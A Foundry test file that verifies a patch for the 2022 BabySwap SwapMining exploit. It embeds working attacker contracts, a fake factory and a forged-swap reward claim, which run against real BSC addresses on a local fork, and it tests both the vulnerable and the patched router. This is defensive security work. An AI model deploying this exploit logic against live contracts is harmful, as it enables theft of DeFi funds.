// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the BabySwap SwapMining exploit (BSC, Oct 2022).
//
// The fix (patch/fix.diff): BabySmartRouter reports a hop to SwapMining.swap() only
// when the caller-supplied factory for that hop is the router's own BabySwap
// `factory` (the test routerFee() already uses). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain router's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-10-BabySwap_exp --match-path test/BabySwap_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IWBNBLike is IERC20Like {
    function deposit() external payable;
}

interface IBabySmartRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] memory path,
        address[] memory factories,
        uint256[] memory fees,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory amounts);
}

interface ISwapMiningLike {
    function takerWithdraw() external;
    function pairOfPid(address pair) external view returns (uint256);
    function userInfo(uint256 pid, address user) external view returns (uint256 quantity, uint256 blockNumber);
}

IWBNBLike constant WBNB = IWBNBLike(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20Like constant USDT = IERC20Like(0x55d398326f99059fF775485246999027B3197955);
IERC20Like constant BABY = IERC20Like(0x53E562b9B7E5E94b81f10e96Ee70Ad06df3D2657);
IBabySmartRouter constant ROUTER = IBabySmartRouter(0x8317c460C22A9958c27b4B6403b98d2Ef4E2ad32);
ISwapMiningLike constant SWAP_MINING = ISwapMiningLike(0x5c9f1A9CeD41cCC5DcecDa5AFC317b72f1e49636);
address constant BABYSWAP_FACTORY = 0x86407bEa2078ea5f5EB5A52B2caA963bC1F889Da;
address constant BABY_USDT_PAIR = 0xE730C7B7470447AD4886c763247012DfD233bAfF;

/// The attacker's fake factory/pair from test/BabySwap_exp.sol (verbatim logic).
contract FakeFactory {
    address Owner;

    constructor() {
        Owner = msg.sender;
    }

    function getPair(address, address) external view returns (address pair) {
        pair = address(this);
    }

    function getReserves() external pure returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast) {
        reserve0 = 10_000_000_000 * 1e18;
        reserve1 = 1;
        blockTimestampLast = 0;
    }

    function swap(uint256, uint256, address, bytes calldata) external {
        if (WBNB.balanceOf(address(this)) > 0) WBNB.transfer(Owner, WBNB.balanceOf(address(this)));
    }
}

/// The DeFiHackLabs attack from test/BabySwap_exp.sol (testExploit body), moved into
/// its own contract so it can run against both router versions.
contract BabySwapAttacker {
    /// Steps 0-3: two fake swaps through a FakeFactory, then claim the mining reward.
    function forgeAndClaim() public payable {
        WBNB.deposit{value: 20_000}();
        WBNB.approve(address(ROUTER), type(uint256).max);
        BABY.approve(address(ROUTER), type(uint256).max);
        FakeFactory factory = new FakeFactory();

        address[] memory factories = new address[](1);
        factories[0] = address(factory);
        uint256[] memory fees = new uint256[](1);
        fees[0] = 0;

        address[] memory path1 = new address[](2);
        path1[0] = address(WBNB);
        path1[1] = address(USDT);
        ROUTER.swapExactTokensForTokens(10_000, 0, path1, factories, fees, address(this), block.timestamp);

        address[] memory path2 = new address[](2);
        path2[0] = address(WBNB);
        path2[1] = address(BABY);
        ROUTER.swapExactTokensForTokens(10_000, 0, path2, factories, fees, address(this), block.timestamp);

        SWAP_MINING.takerWithdraw();
    }

    /// The full attack: forge, claim, then sell all BABY for USDT via the real factory.
    function run() external payable {
        forgeAndClaim();
        address[] memory path = new address[](2);
        path[0] = address(BABY);
        path[1] = address(USDT);
        address[] memory factories = new address[](1);
        factories[0] = BABYSWAP_FACTORY;
        uint256[] memory fees = new uint256[](1);
        fees[0] = 3000;
        ROUTER.swapExactTokensForTokens(BABY.balanceOf(address(this)), 0, path, factories, fees, address(this), block.timestamp);
    }
}

contract BabySwapPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x8317c460c22a9958c27b4b6403b98d2ef4e2ad32.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 21_811_979);
        vm.label(address(ROUTER), "BabySmartRouter");
        vm.label(address(SWAP_MINING), "SwapMining");
        vm.label(address(BABY), "BABY");
        vm.label(address(USDT), "USDT");
        vm.label(address(WBNB), "WBNB");
    }

    // The fork state already holds code at this test contract's first CREATE addresses
    // (the original PoC deployed there), so attackers are deployed with CREATE2.

    function _applyPatch() internal {
        vm.etch(address(ROUTER), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original router the attack drains SwapMining's BABY and nets ~24,245 USDT.
    function test_vulnerable_exploitDrainsSwapMining() public {
        uint256 miningBefore = BABY.balanceOf(address(SWAP_MINING));
        BabySwapAttacker attacker = new BabySwapAttacker{salt: bytes32(uint256(1))}();
        attacker.run{value: 20_000}();
        uint256 drained = miningBefore - BABY.balanceOf(address(SWAP_MINING));
        emit log_named_decimal_uint("vulnerable: BABY drained from SwapMining", drained, 18);
        emit log_named_decimal_uint("vulnerable: attacker USDT", USDT.balanceOf(address(attacker)), 18);
        assertGt(drained, 1_000_000e18, "SwapMining should lose > 1M BABY");
        assertGt(USDT.balanceOf(address(attacker)), 24_000e18, "attacker should net > 24k USDT");
    }

    /// Same attack, patched router: nothing is credited, nothing is paid, the cash-out reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 miningBefore = BABY.balanceOf(address(SWAP_MINING));
        uint256 pidUsdt = SWAP_MINING.pairOfPid(_pairFor(address(WBNB), address(USDT)));
        uint256 pidBaby = SWAP_MINING.pairOfPid(_pairFor(address(WBNB), address(BABY)));

        // The full attack reverts at the cash-out: there is no BABY to sell.
        BabySwapAttacker attacker = new BabySwapAttacker{salt: bytes32(uint256(1))}();
        vm.expectRevert(bytes("BabyLibrary: INSUFFICIENT_INPUT_AMOUNT"));
        attacker.run{value: 20_000}();

        // Steps 0-3 on their own: the fake swaps go through but earn no mining weight.
        BabySwapAttacker attacker2 = new BabySwapAttacker{salt: bytes32(uint256(2))}();
        attacker2.forgeAndClaim{value: 20_000}();
        (uint256 qUsdt,) = SWAP_MINING.userInfo(pidUsdt, address(attacker2));
        (uint256 qBaby,) = SWAP_MINING.userInfo(pidBaby, address(attacker2));
        emit log_named_uint("patched: attacker quantity, WBNB/USDT pool", qUsdt);
        emit log_named_uint("patched: attacker quantity, WBNB/BABY pool", qBaby);
        emit log_named_decimal_uint("patched: BABY paid by takerWithdraw", BABY.balanceOf(address(attacker2)), 18);
        assertEq(qUsdt, 0, "no forged quantity in the WBNB/USDT pool");
        assertEq(qBaby, 0, "no forged quantity in the WBNB/BABY pool");
        assertEq(BABY.balanceOf(address(attacker2)), 0, "takerWithdraw pays nothing");
        assertEq(BABY.balanceOf(address(SWAP_MINING)), miningBefore, "SwapMining keeps its BABY");
        assertEq(USDT.balanceOf(address(attacker2)), 0, "no USDT profit");
    }

    /// An honest swap through BabySwap's own factory is still reported and earns exactly
    /// the same mining quantity as on the original router, and the reward can be claimed.
    function test_patched_honestSwapStillMines() public {
        address trader = makeAddr("trader");
        uint256 amountIn = 10_000e18;
        uint256 pid = SWAP_MINING.pairOfPid(BABY_USDT_PAIR);

        uint256 snap = vm.snapshotState();
        (uint256 qOriginal, uint256 outOriginal) = _honestSwap(trader, amountIn, pid);
        vm.revertToState(snap);

        _applyPatch();
        (uint256 qPatched, uint256 outPatched) = _honestSwap(trader, amountIn, pid);
        emit log_named_decimal_uint("honest: USDT out (equal on both routers)", outPatched, 18);
        emit log_named_uint("honest: mining quantity, original router", qOriginal);
        emit log_named_uint("honest: mining quantity, patched router", qPatched);
        assertGt(qPatched, 0, "honest swap is still reported to SwapMining");
        assertEq(qPatched, qOriginal, "same mining credit as the original router");
        assertEq(outPatched, outOriginal, "same swap output as the original router");

        vm.roll(block.number + 100);
        vm.prank(trader);
        SWAP_MINING.takerWithdraw();
        emit log_named_decimal_uint("honest: BABY reward claimed", BABY.balanceOf(trader), 18);
        assertGt(BABY.balanceOf(trader), 0, "honest trader can claim a mining reward");
    }

    function _honestSwap(address trader, uint256 amountIn, uint256 pid) internal returns (uint256 q, uint256 out) {
        deal(address(BABY), trader, amountIn);
        vm.startPrank(trader);
        BABY.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(BABY);
        path[1] = address(USDT);
        address[] memory factories = new address[](1);
        factories[0] = BABYSWAP_FACTORY;
        uint256[] memory fees = new uint256[](1);
        fees[0] = 3000;
        ROUTER.swapExactTokensForTokens(amountIn, 0, path, factories, fees, trader, block.timestamp);
        vm.stopPrank();
        (q,) = SWAP_MINING.userInfo(pid, trader);
        out = USDT.balanceOf(trader);
        assertEq(BABY.balanceOf(trader), 0, "all BABY sold");
    }

    function _pairFor(address a, address b) internal view returns (address) {
        (bool ok, bytes memory ret) = BABYSWAP_FACTORY.staticcall(abi.encodeWithSignature("getPair(address,address)", a, b));
        require(ok, "getPair");
        return abi.decode(ret, (address));
    }
}
